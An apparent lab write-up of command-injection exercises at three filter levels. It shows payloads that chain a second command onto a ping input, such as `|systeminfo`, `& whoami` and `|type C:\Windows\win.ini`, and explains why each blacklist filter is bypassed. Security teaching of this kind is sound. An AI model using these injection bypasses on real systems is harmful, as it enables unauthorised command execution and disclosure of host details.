### 1 Operator (Low)

- **Payload tested:** `192.168.1.17 || ipconfig`
- **Executed command:** `ping  192.168.1.17 || ipconfig`
- **Observation:** Only the `ping` output is displayed; `ipconfig` is not executed.
![Low 1](assets/ci1.png)
**Reason:**
In shell logic, `||` is a logical OR operator. The second command is executed **only if the first command fails** (returns a non-zero exit status). Since `ping 192.168.1.17` succeeded (`Received = 4, Lost = 0`), the shell short-circuits and skips `ipconfig`.

**To execute the injected command successfully:**
- Use pipe: `192.168.1.17 | ipconfig`
- Use logical AND: `192.168.1.17 && ipconfig`
- Force the first command to fail: `192.168.1.99 || ipconfig`

This confirms the input is still interpreted by the shell, but command execution depends on the shell operator semantics.

### 2 Operator (Medium)
    Blocked characters: && and ; (removed via str_replace)

    Payload tested: 192.168.1.17 | tasklist

    Executed command: ping 192.168.1.17 | tasklist

    Observation: tasklist executes and lists all running Windows processes.
![ci medium](assets/ci2.png)
Reason:
The Medium filter only strips && and ;. The pipe character | is not in the blacklist, so str_replace() leaves the input unchanged. The shell still interprets | as a command separator and runs tasklist.

Other bypasses at Medium:
    Single &: 192.168.1.17 & whoami
    Logical OR: 192.168.1.17 || ipconfig

   ### 2 Operator (High)

    Blocked characters: &, ;, ||, | (pipe + space), -, $, (, ), `

    Payload tested: 192.168.1.17|systeminfo (di input tertulis ping 192.168.1.17|systeminfo tanpa spasi setelah |)

    Executed command: ping 192.168.1.17|systeminfo
![ci high](assets/ci3.png)
    Observation: systeminfo executes and discloses full host details (OXNOEL, Windows 11 Home Single Language, OS build, hardware, network adapters, etc.).

Reason:
The High filter uses str_replace() to remove | (pipe followed by a space) along with several other characters. Because there is no space directly after |, the string |systeminfo does not match '| ' and bypasses the filter. The shell still interprets | as a pipe and executes systeminfo.

Other bypasses at High:

    Avoid | (pipe + space) and -, $, (, ), backticks:
    192.168.1.17|whoami
    192.168.1.17|tasklist
    192.168.1.17|type C:\Windows\win.ini